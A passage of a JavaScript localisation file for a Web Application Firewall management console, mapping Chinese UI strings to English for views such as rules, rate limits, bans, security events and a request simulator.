/* Web Application Firewall — Security Console Frontend */

if (window.NREUI && window.NREUI.i18n && typeof window.NREUI.i18n.registerPhrases === "function") {
  const translatePart = (part, whole) => {
    const trimmed = String(part || "").trim();
    if (!trimmed || trimmed === whole) return trimmed;
    return window.NREUI.i18n.translatePhrase(trimmed);
  };
  window.NREUI.i18n.registerPhrases({
    exact: {
      "筛选": "Filter",
      "分类": "Category",
      "来源": "Source",
      "内置规则分类": "Managed rule categories",
      "站点": "Sites",
      "事件": "Events",
      "模拟": "Test",
      "Web 防护": "Web protection",
      "全局 Web 防护": "Global Web protection",
      "Web 规则": "Web rules",
      "IP 访问控制": "IP access control",
      "全局 IP 访问控制": "Global IP access control",
      "全局防护开关": "Global protection switches",
      "未保存": "Unsaved",
      "重新开启": "Enable",
      "最近的 Web 事件": "Recent Web events",
      "暂无 Web 安全事件。": "No recent Web events.",
      "查看全部": "View all",
      "按分类筛选或批量调整": "Filter or edit rule groups",
      "搜索规则、编号或特征": "Find rules by name, ID or pattern",
      "添加 IP 规则": "Add IP rule",
      "统计范围为当前节点的近期事件。": "Based on recent events on this node.",
      "WAF 与 IP 访问控制": "WAF and IP access",
      "安全 / 请求防护": "Security / Request Protection",
      "集中观测节点防护态势，精细编排站点覆盖、规则引擎、频控封禁与在线模拟调试。":
        "Monitor node security posture and configure site overlays, rule engine, rate limits, bans, and dry-run simulation.",
      "节点": "Node",
      "Web 设置": "Web settings",
      "调整 Web 防护设置与场景预设": "Configure global protection settings and scenario presets",
      "刷新数据": "Refresh",
      "正在加载防护状态…": "Loading protection status...",
      "正在刷新…": "Refreshing...",
      "暂时无法加载防护设置": "Unable to load Web Application Firewall",
      "页面没有拿到防护状态。请检查网络与宿主连接后重试。":
        "Could not load protection status. Check network and host connectivity, then retry.",
      "重新加载": "Reload",
      "无权管理防护设置": "Access denied to Web Application Firewall",
      "当前账号没有该节点的防火墙管理权限。请确认节点归属，或联系管理员开通权限后重试。":
        "Your account does not have permission to manage WAF on this node. Verify node ownership or contact an administrator.",
      "重新检查权限": "Recheck Permissions",
      "未选择节点": "No node selected",
      "请先选择已安装 WAF 的节点。": "Select a node with WAF installed.",
      "防护执行面暂时不可用": "Protection runtime temporarily unavailable",
      "管理页已打开，但暂时无法读取该节点上的 HTTP 入口防护状态。请刷新重试或确认节点策略面已投影。":
        "The console opened, but HTTP entry protection cannot be read yet. Refresh or verify the node's policy runtime.",
      "防火墙工作区": "WAF workspace",
      "防火墙主视图": "WAF primary views",
      "总览": "Overview",
      "防护站点": "Protected Sites",
      "规则与频控": "Rules & Rate Limit",
      "安全事件": "Security Events",
      "模拟调试": "Simulator",
      "拦截中": "Blocking",
      "发现缺口": "Protection Gaps",
      "例如 block-admin": "e.g. block-admin",
      "仅观察": "Observe Only",
      "已关闭": "Off",
      "观察中": "Observing",
      "正在确认节点防护状态": "Checking node protection posture",
      "基于当前节点的入口挂载与实例全局策略评估实时防护覆盖。":
        "Evaluating live protection coverage from attached HTTP entries and global policy.",
      "调整防护与预设": "Settings & Presets",
      "检查站点": "Inspect Sites",
      "在线模拟调试": "Open Simulator",
      "站点防护覆盖": "Site Coverage",
      "入口防护覆盖分布": "Entry protection coverage distribution",
      "当前策略资产": "Active Policy Footprint",
      "正在统计…": "Calculating...",
      "已拦截": "Blocked",
      "命中规则并拒绝 · 查看事件": "Blocked by WAF · View events",
      "仅观察命中": "Observe Hits",
      "记录命中并放行 · 查看事件": "Logged and allowed · View events",
      "检查未完成": "Incomplete Checks",
      "请求体超窗或来源未验 · 排查原因": "Truncated body or unverified source · Investigate",
      "需要关注": "Needs Attention",
      "优先处理防护缺口、观察态入口与检查异常。":
        "Prioritize protection gaps, observe-only sites, and inspection anomalies.",
      "攻击洞察": "Attack Insights",
      "点击任意条形可跳转至筛选后的安全事件。": "Click any bar to filter matching security events.",
      "攻击洞察维度": "Attack insight dimensions",
      "Top 分类": "Top Categories",
      "高频规则": "Top Rules",
      "高频路径": "Top Paths",
      "高频来源": "Top Sources",
      "暂无聚合数据": "No aggregation data",
      "统计基于当前宿主事件窗口内返回的记录，不代表全历史统计。":
        "Statistics reflect only events in the current host window, not all-time history.",
      "最近事件": "Recent Events",
      "快速审视最新命中与跳过记录，点击行可打开完整诊断抽屉。":
        "Inspect the latest matches and skipped checks; click any row for full diagnostics.",
      "查看全部": "View All",
      "最近安全事件": "Recent security events",
      "当前节点近期没有返回安全事件记录。": "No recent security events returned for this node.",
      "当前节点": "Current Node",
      "全局生效": "Global Policy",
      "管理当前节点上每个 HTTP 入口的防护模式，或通过覆盖配置按站点独立微调档位、阈值与停用规则组。":
        "Manage protection modes per HTTP entry on this node or fine-tune profile, threshold, and disabled groups via site overlays.",
      "全部观察": "Observe all",
      "全部状态": "All statuses",
      "防护关闭": "Protection off",
      "入口停用": "Entry disabled",
      "全部拦截": "Block all",
      "搜索域名、后端或 ID": "Domain, backend or ID",
      "搜索防护站点": "Search protected sites",
      "入口状态筛选": "Filter by entry status",
      "全部": "All",
      "仅检测": "Observe",
      "未防护": "Unprotected",
      "已停用": "Disabled",
      "HTTP 入口防护列表": "HTTP entry protection list",
      "站点 / 后端": "Site / Backend",
      "状态": "Status",
      "覆盖策略": "Active Overlay",
      "防护模式": "Protection Mode",
      "操作": "Actions",
      "还没有 HTTP 入口": "No HTTP entries yet",
      "先在节点上配置 HTTP 入口，再回到此处管理站点防护模式与覆盖配置。":
        "Configure an HTTP entry on this node first, then return here to manage site protection.",
      "HTTP 入口分页": "HTTP entry pagination",
      "统一管理 10 大类内置规则库、可视化 IF-THEN 自定义规则、精准放行例外及 QPS 频控与动态封禁策略。":
        "Manage the 10-category built-in ruleset, visual IF-THEN custom rules, exclusions, QPS rate limits, and adaptive bans.",
      "新建自定义规则": "New Custom Rule",
      "新建放行例外": "New Exclusion",
      "新建频控规则": "New Rate Rule",
      "规则子视图": "Rule sub-views",
      "内置规则库": "Managed Rules",
      "自定义规则": "Custom Rules",
      "放行例外": "Exclusions",
      "频控与封禁": "Rate Limit & Bans",
      "攻击分类矩阵": "Attack Category Matrix",
      "点击卡片按分类筛选下方规则，或直接切换整组处置模式。":
        "Click a category card to filter rules below, or change the group mode inline.",
      "点击按分类筛选，或调整整组处置模式":
        "Click a category to filter rules, or adjust its group mode",
      "显示全部分类": "Show All Categories",
      "内置规则 10 大分类": "10 managed rule categories",
      "搜索规则 ID、名称、说明或特征模式": "Search rule ID, name, description, or pattern",
      "搜索内置规则": "Search managed rules",
      "最低档位": "Min Profile",
      "全部档位": "All Profiles",
      "宽松": "Relaxed",
      "平衡": "Balanced",
      "严格": "Strict",
      "检查目标": "Inspection Target",
      "全部目标": "All Targets",
      "路径": "Path",
      "查询参数": "Query",
      "请求头": "Headers",
      "请求体": "Body",
      "方法": "Method",
      "启用状态": "Enabled Status",
      "全部状态": "All Statuses",
      "已启用": "Enabled",
      "仅看已覆写": "Overridden Only",
      "内置规则明细": "Managed rules table",
      "规则": "Rules",
      "分类 / 档位": "Category / Profile",
      "分值": "Score",
      "模式覆写": "Mode Override",
      "没有符合当前筛选条件的内置规则。": "No managed rules match the current filters.",
      "内置规则分页": "Managed rules pagination",
      "自定义规则额度": "Custom Rule Quota",
      "搜索规则 ID、名称、说明或条件值": "Search rule ID, name, description, or value",
      "搜索自定义规则": "Search custom rules",
      "动作筛选": "Filter by action",
      "全部动作": "All Actions",
      "拦截": "Block",
      "放行跳过": "Allow Skip",
      "累加异常分": "Add Score",
      "状态筛选": "Filter by status",
      "导入": "Import",
      "导出 JSON": "Export JSON",
      "添加自定义规则": "Add Custom Rule",
      "批量启用": "Enable Selected",
      "批量停用": "Disable Selected",
      "批量删除": "Delete Selected",
      "自定义规则列表": "Custom rules list",
      "全选自定义规则": "Select all custom rules",
      "优先级 / 规则": "Priority / Rule",
      "IF → THEN 规则摘要": "IF → THEN Summary",
      "启用": "Enabled",
      "还没有自定义规则": "No custom rules yet",
      "使用可视化 IF-THEN 构造器或一键模板，快速编排自定义拦截、观察与放行规则。":
        "Use the visual IF-THEN builder or starter templates to author custom deny, observe, and skip rules.",
      "自定义规则分页": "Custom rules pagination",
      "放行例外额度": "Exclusion Quota",
      "搜索例外 ID、规则、路径、方法或域名": "Search exclusion ID, rule, path, method, or host",
      "搜索放行例外": "Search exclusions",
      "规则组筛选": "Filter by rule group",
      "全部规则组": "All Rule Groups",
      "按入口 ID 筛选": "Filter by Entry ID",
      "添加放行例外": "Add Exclusion",
      "放行例外列表": "Exclusions list",
      "全选放行例外": "Select all exclusions",
      "例外标识": "Exclusion ID",
      "作用范围与跳过目标": "Scope & Skipped Target",
      "还没有放行例外": "No exclusions yet",
      "定位误报后，可在安全事件详情中一键创建精确排除，或在此手动添加。":
        "Create targeted false-positive exclusions from event details or add one manually here.",
      "放行例外分页": "Exclusions pagination",
      "频控与临时封禁基于节点本地原子状态生效，不跨节点同步。":
        "Rate limits and temporary bans use node-local atomic state and do not sync across nodes.",
      "QPS 频控规则": "QPS Rate Rules",
      "按入口、路径前缀与请求方法限制单源与全局速率，超限时自动降速或触发阶梯临时封禁。":
        "Limit per-source and global request rates by entry, path prefix, and method with slowdown or tiered bans.",
      "按入口 ID 筛选频控规则": "Filter rate rules by entry ID",
      "添加频控规则": "Add Rate Rule",
      "QPS 频控规则列表": "QPS rate rules list",
      "规则 / 范围": "Rule / Scope",
      "单源 / 全局配额": "Source / Global Quota",
      "降速与阶梯封禁": "Slowdown & Tiered Ban",
      "还没有 QPS 频控规则。可为登录、搜索或高频 API 添加精细限速。":
        "No QPS rate rules yet. Add rules to protect login, search, or high-frequency API endpoints.",
      "攻击动态封禁": "Adaptive Attack Ban",
      "未保存": "Unsaved",
      "同一来源在滑动窗口内多次违规或累计异常分达标时，自动触发阶梯临时封禁并返回 429。":
        "Automatically apply tiered temporary bans (HTTP 429) when a source exceeds score or violation thresholds within a sliding window.",
      "启用动态封禁": "Enable Adaptive Ban",
      "统计窗口（秒）": "Window (sec)",
      "累计异常分阈值": "Score Threshold",
      "违规次数阈值": "Violation Threshold",
      "降速惩罚倍率": "Slowdown Factor",
      "阶梯封禁时长（秒，逗号分隔最多 4 级）": "Tiered Ban Durations (sec, comma-separated, max 4)",
      "例如 60, 300, 1800": "e.g. 60, 300, 1800",
      "快捷封禁时长": "Quick ban durations",
      "1分 → 5分": "1m → 5m",
      "1分 → 5分 → 30分": "1m → 5m → 30m",
      "5分 → 30分 → 2小时": "5m → 30m → 2h",
      "封禁触发时自动返回 HTTP 429 与 Retry-After 响应头。":
        "Active bans automatically respond with HTTP 429 and Retry-After.",
      "保存动态封禁设置": "Save Adaptive Ban Settings",
      "当前节点活跃封禁": "Active Node Bans",
      "实时展示当前节点内存中的活跃临时封禁，支持一键立即解封。":
        "Inspect live in-memory temporary bans on this node and unban with one click.",
      "刷新封禁": "Refresh Bans",
      "节点当前离线或不支持实时封禁状态查询。":
        "Node is currently offline or does not support live ban inspection.",
      "活跃封禁列表": "Active bans list",
      "封禁来源": "Banned Source",
      "触发规则 / 原因": "Rule / Reason",
      "阶梯": "Tier",
      "剩余时长": "Remaining TTL",
      "当前节点没有活跃的临时封禁记录。": "No active temporary bans on this node.",
      "查看命中与跳过事件，支持多维筛选、游标分页、追踪号复制、模拟重放与三选一快捷放行误报。":
        "Triage matched and skipped events with filters, cursor pagination, event ID copy, simulator replay, and 3-scope exclusions.",
      "按处置结果筛选": "Filter by disposition",
      "搜索追踪号、站点、路径、来源 IP 或规则 ID": "Search event ID, site, path, source IP, or rule ID",
      "搜索安全事件": "Search security events",
      "时间范围": "Time Range",
      "全部时间": "All Time",
      "最近 1 小时": "Last 1 hour",
      "最近 24 小时": "Last 24 hours",
      "最近 7 天": "Last 7 days",
      "高级筛选": "Advanced Filters",
      "收起筛选": "Hide Filters",
      "重置": "Reset",
      "请求路径": "Request Path",
      "如 /api/": "e.g. /api/",
      "攻击分类": "Attack Category",
      "全部分类": "All Categories",
      "规则 ID": "Rule ID",
      "如 managed-sqli-union": "e.g. managed-sqli-union",
      "来源地址": "Source IP",
      "如 203.0.113.10": "e.g. 203.0.113.10",
      "安全事件列表": "Security events list",
      "时间": "Time",
      "请求": "Request",
      "请求（方法 · 站点 · 路径）": "Request (Method · Site · Path)",
      "命中规则 / 评分": "Matched Rule / Score",
      "处置": "Disposition",
      "暂无可用的事件记录": "No event records available",
      "宿主当前未返回符合条件的事件记录，不能据此判断未发生攻击。":
        "The host returned no matching records; this does not guarantee no attacks occurred.",
      "安全事件分页": "Security event pagination",
      "纯模拟测试，不会产生真实拦截事件或修改运行状态":
        "Dry-run only: produces no real events or state changes",
      "构造测试请求": "Request Builder",
      "与引擎同源解码、安全正则与评分逻辑，实时验证规则与排除效果。":
        "Evaluate requests with engine-identical normalization, safe regex, anomaly scoring, and exclusions.",
      "粘贴 cURL / HTTP": "Paste cURL / HTTP",
      "粘贴 cURL 命令或原始 HTTP 报文": "Paste a cURL command or raw HTTP request",
      "解析并填充": "Parse & Fill",
      "收起": "Close",
      "快捷测试样本": "Quick test payloads",
      "快捷样本": "Samples",
      "SQLi 注入": "SQLi",
      "XSS 脚本": "XSS",
      "路径穿越": "LFI",
      "命令注入": "RCE",
      "正常 JSON": "Benign JSON",
      "目标入口策略": "Target Entry Policy",
      "全局默认策略": "Global Default Policy",
      "HTTP 方法": "HTTP Method",
      "请求主机 (Host)": "Host",
      "例如 api.example.com": "e.g. api.example.com",
      "模拟来源 IP": "Source IP",
      "例如 203.0.113.10": "e.g. 203.0.113.10",
      "例如 /api/v1/search": "e.g. /api/v1/search",
      "查询参数（不含 ?）": "Query String (without ?)",
      "例如 id=1&q=test": "e.g. id=1&q=test",
      "请求头（每行一条 Header: Value）": "Headers (one Header: Value per line)",
      "输入 JSON、表单或待测载荷": "Enter JSON, form data, or test payload",
      "模拟请求体超出检查窗口被截断": "Simulate body truncated beyond inspection window",
      "清空输入": "Clear",
      "运行模拟调试": "Run Simulation",
      "正在模拟…": "Simulating...",
      "模拟判定结果": "Simulation Verdict",
      "展示最终处置、异常评分标尺、命中轨迹、排除依据与规范化视图。":
        "Displays final verdict, anomaly score gauge, matched rules, exclusions, and normalized views.",
      "选择快捷样本、粘贴 cURL 或填写左侧请求参数，点击“运行模拟调试”查看完整判定。":
        "Pick a sample, paste cURL/HTTP, or fill in the request form, then click Run Simulation.",
      "确认操作": "Confirm Action",
      "关闭": "Close",
      "取消": "Cancel",
      "确认": "Confirm",
      "安全事件详情": "Security Event Details",
      "审视追踪号、命中载荷与异常评分，可直接重放模拟或快捷放行误报。":
        "Inspect event ID, redacted payload, and score, then replay in Simulator or create a quick exclusion.",
      "关闭事件详情": "Close event details",
      "带入模拟调试": "Open in Simulator",
      "排除此路径": "Exclude Path",
      "排除规则组": "Exclude Group",
      "排除此规则": "Exclude Rule",
      "防护设置与场景预设": "Protection Settings & Presets",
      "一键应用推荐业务场景，或微调实例全局默认防护策略。":
        "Apply recommended workload presets or fine-tune global default protection settings.",
      "关闭防护设置": "Close protection settings",
      "一键场景预设": "Scenario Presets",
      "选择业务场景预览参数变更并一键应用，保留自定义规则不被清空。":
        "Preview and apply workload-tuned profiles while preserving your custom rules.",
      "作用于所有未配置站点级覆盖的 HTTP 入口。":
        "Applies to all HTTP entries without site-specific overrides.",
      "默认防护模式": "Default Mode",
      "仅检测（观察中）": "Observe Only",
      "检测并拦截": "Detect & Block",
      "防护档位": "Protection Profile",
      "宽松（默认阈值 8）": "Relaxed (Threshold 8)",
      "平衡（默认阈值 5）": "Balanced (Threshold 5)",
      "严格（默认阈值 3）": "Strict (Threshold 3)",
      "异常评分阈值": "Anomaly Score Threshold",
      "0 表示自动跟随当前档位默认阈值": "0 follows the active profile default threshold",
      "请求体检查窗口": "Body Inspection Window",
      "8 KiB（默认）": "8 KiB (Default)",
      "超窗请求体处置": "Truncated Body Action",
      "仅检前缀并在未命中时静默放行": "Inspect prefix, allow silently if clean",
      "仅检前缀并记录检查未完成事件": "Inspect prefix, log incomplete check",
      "直接拒绝超出检查窗口的请求体": "Deny requests exceeding body window",
      "自定义拦截状态码": "Custom Block Status",
      "默认 (403)": "Default (403)",
      "自定义拦截提示语": "Custom Block Message",
      "留空使用默认提示": "Leave blank for default message",
      "保存全局策略": "Save Global Policy",
      "站点覆盖配置": "Site Overlay Configuration",
      "仅填写需要覆盖的项目，留空则继承全局策略。":
        "Only fill fields to override; leave others empty to inherit global policy.",
      "关闭覆盖配置": "Close overlay configuration",
      "继承全局": "Inherit",
      "异常评分阈值（0=继承）": "Anomaly Threshold (0 = inherit)",
      "静默放行": "Allow Silently",
      "记录跳过事件": "Log Skipped Event",
      "拒绝超窗请求体": "Deny Truncated Body",
      "在此站点停用的内置规则组": "Disabled Managed Rule Groups on This Site",
      "留空继承全局": "Blank inherits global",
      "需要按此入口配置精准放行例外或 QPS 频控？":
        "Need entry-scoped exclusions or QPS rate rules for this site?",
      "管理此入口的放行例外 →": "Manage Exclusions for This Entry →",
      "管理此入口的频控 →": "Manage Rate Rules for This Entry →",
      "恢复继承全局": "Reset to Inherit Global",
      "保存覆盖配置": "Save Overlay",
      "通过可视化 IF-THEN 条件构造器编排多条件拦截、观察、放行与评分规则。":
        "Compose multi-condition deny, observe, allow-skip, or scoring rules visually.",
      "关闭规则编辑器": "Close rule editor",
      "一键启动模板：": "Starter Templates:",
      "拦截管理后台": "Block Admin Path",
      "屏蔽恶意 UA": "Block Malicious UA",
      "IP / 网段控制": "IP / CIDR Control",
      "高危请求体拦截": "High-Risk Body Block",
      "空白规则": "Blank Rule",
      "小写字母开头，可含小写字母、数字和连字符。":
        "Start with a lowercase letter; lowercase letters, digits, and hyphens only.",
      "规则名称（可选）": "Rule Name (optional)",
      "例如 拦截外部访问管理后台": "e.g. Block external admin access",
      "优先级（越小越先执行）": "Priority (lower runs first)",
      "启用此规则": "Enable this rule",
      "备注说明（可选）": "Description (optional)",
      "记录规则用途或关联工单": "Describe purpose or ticket reference",
      "当请求满足": "When request matches",
      "条件组合逻辑": "Condition logic",
      "全部条件 (ALL)": "ALL Conditions",
      "任一条件 (ANY)": "ANY Condition",
      "+ 添加条件": "+ Add Condition",
      "执行动作": "Execute action",
      "命中动作": "Action",
      "拦截 (deny)": "Block",
      "仅观察 (observe)": "Observe",
      "放行跳过 (allow_skip)": "Allow Skip",
      "累加异常分 (score)": "Add Score",
      "累加异常分值（1–100）": "Anomaly Score (1–100)",
      "跳过指定规则 ID（可选）": "Skip Specific Rule ID (optional)",
      "留空则按规则组或跳过全部": "Blank uses skip groups or skips all",
      "跳过指定规则组（均留空时跳过全部后续检查）":
        "Skip Specific Rule Groups (leave both blank to skip all remaining checks)",
      "规则预览": "Rule Preview",
      "保存规则": "Save Rule",
      "按规则、规则组、路径、方法、入口或域名精确排除误报。":
        "Exclude false positives by rule, rule group, path, method, entry, or host.",
      "关闭放行例外": "Close exclusion editor",
      "例外 ID（可选）": "Exclusion ID (optional)",
      "留空自动生成": "Auto-generated if blank",
      "规则 ID（可选）": "Rule ID (optional)",
      "例如 managed-xss-script 或 *": "e.g. managed-xss-script or *",
      "规则分类组（可选）": "Rule Group (optional)",
      "不限规则组": "Any Rule Group",
      "全部规则组 (*)": "All Rule Groups (*)",
      "HTTP 方法（可选）": "HTTP Method (optional)",
      "全部方法": "All Methods",
      "路径匹配方式": "Path Match Type",
      "路径前缀 (path_prefix)": "Path Prefix (path_prefix)",
      "精确路径 (path)": "Exact Path (path)",
      "请求路径（可选）": "Request Path (optional)",
      "例如 /api/upload": "e.g. /api/upload",
      "限定入口 ID（可选）": "Entry ID (optional)",
      "留空表示所有入口": "Blank applies to all entries",
      "限定站点域名（可选）": "Host (optional)",
      "例如 media.example.com": "e.g. media.example.com",
      "启用此放行例外": "Enable this exclusion",
      "保存例外": "Save Exclusion",
      "配置单源或全局速率配额，可选动态降速与阶梯封禁。":
        "Configure per-source or global rate quotas with optional slowdown and tiered bans.",
      "关闭频控编辑": "Close rate rule editor",
      "频控规则 ID": "Rate Rule ID",
      "例如 login-qps": "e.g. login-qps",
      "超限动作": "Limit Action",
      "拦截返回 429 (deny)": "Block with 429",
      "仅检测记录 (observe)": "Observe Only (observe)",
      "路径前缀（可选）": "Path Prefix (optional)",
      "例如 /api/login": "e.g. /api/login",
      "限定 HTTP 方法（留空表示全部方法）": "HTTP Methods (blank matches all)",
      "单源 IP QPS": "Per-Source QPS",
      "单源 IP 突发容量": "Per-Source Burst",
      "全局 QPS（可选）": "Global QPS (optional)",
      "全局突发容量（可选）": "Global Burst (optional)",
      "降速惩罚倍率（0–1000）": "Slowdown Factor (0–1000)",
      "阶梯封禁时长（秒）": "Tiered Ban Durations (sec)",
      "例如 60, 300": "e.g. 60, 300",
      "启用此频控规则": "Enable this rate rule",
      "保存频控规则": "Save Rate Rule",
      "批量导入 JSON": "Bulk Import JSON",
      "粘贴或选择导出的 JSON 文件，建议先校验预览再确认导入。":
        "Paste or choose exported JSON; validate preview before committing.",
      "关闭导入": "Close import",
      "冲突策略": "Conflict Strategy",
      "合并覆盖同 ID (merge)": "Merge & overwrite same ID (merge)",
      "仅追加，重复报错 (append)": "Append only, error on duplicate (append)",
      "跳过已存在 ID (skip)": "Skip existing IDs (skip)",
      "全量替换现有项 (replace)": "Replace all existing items (replace)",
      "从本地文件读取（可选）": "Load from local file (optional)",
      "JSON 内容": "JSON Content",
      "校验预览": "Validate Preview",
      "确认导入": "Commit Import",
      "SQL 注入": "SQL Injection",
      "跨站脚本 (XSS)": "Cross-Site Scripting (XSS)",
      "命令与代码注入": "Command & Code Injection (RCE)",
      "路径穿越与文件包含": "Path Traversal & LFI",
      "SSRF 服务端请求伪造": "SSRF",
      "XXE 外部实体注入": "XXE",
      "模板注入 (SSTI)": "Template Injection (SSTI)",
      "敏感文件探测": "Sensitive File Probing",
      "扫描器与恶意爬虫": "Scanner & Malicious Bots",
      "HTTP 协议异常": "HTTP Protocol Anomaly",
      "默认": "Default",
      "关闭": "Off",
      "观察": "Observe",
      "原始视图": "Raw View",
      "取反": "Negate",
      "移除": "Remove",
      "编辑": "Edit",
      "删除": "Delete",
      "详情": "Details",
      "解封": "Unban",
      "覆盖配置": "Overrides",
      "继承全局策略": "Inherits Global",
      "搜索节点...": "Search nodes...",
      "搜索节点": "Search nodes",
      "在线": "Online",
      "离线": "Offline",
      "排序:": "Sort:",
      "最近活跃": "Last Seen",
      "名称": "Name",
      "没有匹配的节点": "No matching nodes",
      "暂无已安装 Web 防火墙的节点": "No nodes with WAF installed",
      "选择节点": "Select node",
      "刚刚": "just now",
      "节点：选择节点": "Node: Select node",
      "后端 · 未配置": "Backend · Unconfigured",
      "规则 ID 未上报（请升级节点 Agent）": "Rule ID not reported (upgrade node Agent)",
      "检测原因未上报（旧版节点 Agent）": "Reason not reported (legacy node Agent)",
      "未提供原因": "No reason provided",
      "命中检测规则": "Matched detection rule",
      "请求体未完整检查": "Request body not fully inspected",
      "无法确认请求来源": "Unable to verify request source",
      "检查结果详情不可用": "Inspection details unavailable",
      "触发频控限速": "Rate limit exceeded",
      "触发临时封禁": "Active temporary ban",
      "暂时无法管理 Web 防火墙。": "WAF management is temporarily unavailable.",
      "请先选择一台节点。": "Please select a node first.",
      "HTTP 入口不存在。": "HTTP entry does not exist.",
      "Web 防火墙设置无效。": "Invalid WAF settings.",
      "只能切换为观察或拦截。": "Mode can only be switched to observe or deny.",
      "自定义规则无效。": "Invalid custom rule.",
      "分页或筛选参数无效。": "Invalid pagination or filter parameters.",
      "还没有 HTTP 入口。": "No HTTP entries yet.",
      "无权管理 Web 防火墙。": "Permission denied to manage WAF.",
      "防护执行面暂时不可用。": "Protection runtime is temporarily unavailable.",
      "当前账号只有查看权限": "Read-only access",
      "全局策略已保存。": "Global policy saved.",
      "站点覆盖配置已保存。": "Site overlay saved.",
      "已清除站点覆盖，恢复继承全局策略。": "Site overlay cleared; inheriting global policy.",
      "动态封禁设置已保存。": "Adaptive ban settings saved.",
      "频控规则已保存。": "Rate rule saved.",
      "频控规则已删除。": "Rate rule deleted.",
      "已解除临时封禁。": "Temporary ban removed.",
      "自定义规则已保存。": "Custom rule saved.",
      "自定义规则已删除。": "Custom rule deleted.",
      "放行例外已保存。": "Exclusion saved.",
      "放行例外已删除。": "Exclusion deleted.",
      "规则组覆盖已更新。": "Rule group override updated.",
      "内置规则覆写已更新。": "Managed rule override updated.",
      "已更新当前节点的入口防护模式。": "Updated entry protection modes for this node.",
      "批量操作已完成。": "Bulk operation completed.",
      "导出完成。": "Export completed.",
      "导入完成。": "Import completed.",
      "已解析并填充请求参数。": "Parsed and populated request fields.",
      "未能识别有效的 cURL 或 HTTP 请求内容。": "Could not parse a valid cURL or HTTP request.",
      "已将事件请求载入模拟调试器。": "Loaded event request into Simulator.",
      "上一页": "Previous",
      "下一页": "Next",
      "复制": "Copy",
      "已复制": "Copied",
      "复制失败": "Copy failed",
      "未记录": "Not recorded",
      "未标记站点": "Unlabeled Site",
      "已配置覆盖": "Custom Overlay",
      "登录状态已失效": "Session expired",
      "当前登录状态已失效或尚未登录。请重新登录宿主，或刷新页面后重试。":
        "Your session has expired or you are not signed in. Please sign in to the host panel and retry.",
      "网络连接失败": "Network connection failed",
      "无法连接宿主或节点。请检查网络、宿主地址或代理后重试。":
        "Unable to reach the host or node. Check network, host URL, or proxy and retry.",
      "服务暂时不可用": "Service temporarily unavailable",
      "宿主或防护服务暂时不可用。请稍后重试；若持续失败，请联系管理员。":
        "Host or WAF service is temporarily unavailable. Please try again later.",
      "页面没有拿到防护状态。请重新加载；若问题持续，请联系管理员。":
        "Could not fetch protection status. Please reload or contact an administrator.",
      "查看活跃封禁": "View Active Bans",
      "客户端 IP": "Client IP",
      "完整 URI": "Full URI",
      "主机名": "Host",
      "指定请求头": "Specific Header",
      "请求头名": "Header Name",
      "包含": "Contains",
      "精确等于": "Equals",
      "前缀": "Prefix",
      "后缀": "Suffix",
      "通配符": "Glob",
      "安全正则": "Safe Regex",
      "CIDR 网段": "CIDR",
      "大于": "Greater Than",
      "小于": "Less Than",
      "匹配值": "Match Value",
      "请求摘要": "Request Summary",
      "事件追踪号": "Event ID",
      "请求追踪号": "Request ID",
      "发生时间": "Timestamp",
      "命中规则": "Matched Rule",
      "异常分值": "Anomaly Score",
      "检查说明": "Inspection Notes",
      "脱敏命中载荷": "Redacted Matched Payload",
      "规范化解码视图": "Normalized Decoding Views",
      "命中规则明细": "Matched Rules Breakdown",
      "命中的放行例外": "Applied Exclusions",
      "未命中任何规则": "No rules matched",
      "放行": "ALLOW",
      "拦截 403": "BLOCK 403",
      "仅观察命中": "OBSERVE MATCH",
      "入口已停用": "Entry Disabled",
      "防护配置异常": "Config Error",
      "未挂载防护": "Unprotected",
      "当前没有待处理的配置问题": "No pending configuration issues",
      "请持续关注安全事件，留意误报和检查异常。": "Keep monitoring security events for false positives or errors.",
      "存在未完成的请求检查": "Incomplete request inspections detected",
      "请求体截断或来源无法验证，建议排查受影响站点。":
        "Truncated request bodies or unverified sources need investigation.",
      "调查原因": "Investigate",
      "查看站点": "Review Sites",
      "查看封禁": "View Bans",
      "所有站点防护正常": "All Sites Protected",
      "部分站点处于仅观察模式": "Observe Mode Active on Some Sites",
      "发现未挂载防护的站点": "Protection Gaps Detected",
      "当前节点暂无可用站点": "No Active HTTP Entries",
      "确认应用预设": "Confirm Preset Application",
      "应用预设": "Apply Preset",
      "确认切换": "Confirm Switch",
      "切换全部站点为拦截": "Switch All Sites to Block",
      "将把当前节点所有已挂载入口切换为检测并拦截：命中规则的请求将被立即拒绝。":
        "All attached entries on this node will switch to Block mode: matched requests will be denied immediately.",
      "确认恢复继承全局": "Reset Overlay to Inherit Global",
      "将清空该站点的全部独立覆盖项并恢复继承全局策略。":
        "This clears all site-specific overrides and restores global policy inheritance.",
      "确认解封": "Confirm Unban",
      "删除自定义规则": "Delete Custom Rule",
      "删除放行例外": "Delete Exclusion",
      "删除频控规则": "Delete Rate Rule",
      "批量删除": "Bulk Delete",
      "查看事件详情": "View event details",
      "当前记录中没有符合条件的事件，请调整筛选条件。": "No events match the current filters.",
      "没有符合条件的入口，请调整查询条件。": "No matching sites. Adjust your search filters.",
    },
    patterns: [
      [/^节点：(.+)$/, (whole, value) => `Node: ${translatePart(value, whole)}`],
      [/^后端 · (.+)$/, (whole, value) => `Backend · ${translatePart(value, whole)}`],
      [/（离线）$/, " (Offline)"],
      [/^(\d+) 分钟前$/, "$1m ago"],
      [/^(\d+) 小时前$/, "$1h ago"],
      [/^(\d+) 天前$/, "$1d ago"],
      [/^(\d+) 分 (\d+) 秒$/, "$1m $2s"],
      [/^(\d+) 秒$/, "$1s"],
      [/^阶梯 (\d+)$/, "Tier $1"],
      [/^分值 (\d+)$/, "Score $1"],
      [/^已选 (\d+) 项$/, "$1 selected"],
      [/^已停用 (\d+) 组$/, "$1 groups off"],
      [/^阈值 (\d+)$/, "Threshold $1"],
      [/^请求体 (\d+) KiB$/, "Body $1 KiB"],
      [/^(.+)档位 · 阈值 (\d+)$/, (w, p, t) => `${translatePart(p, w)} · Threshold ${t}`],
      [/^共 (\d+) 条 · 第 (\d+)\/(\d+) 页$/, "$1 total · Page $2/$3"],
      [/^本页 (\d+) 条 · 游标分页$/, "$1 on page · Cursor pagination"],
      [/^已应用预设：(.+)$/, (w, n) => `Applied preset: ${translatePart(n, w)}`],
      [/^预校验通过：新增 (\d+) · 更新 (\d+) · 跳过 (\d+) · 导入后总计 (\d+)$/, "Dry-run OK: +$1 added · $2 updated · $3 skipped · $4 total after import"],
      [/^导入成功：新增 (\d+) · 更新 (\d+) · 跳过 (\d+) · 总计 (\d+)$/, "Import OK: +$1 added · $2 updated · $3 skipped · $4 total"],
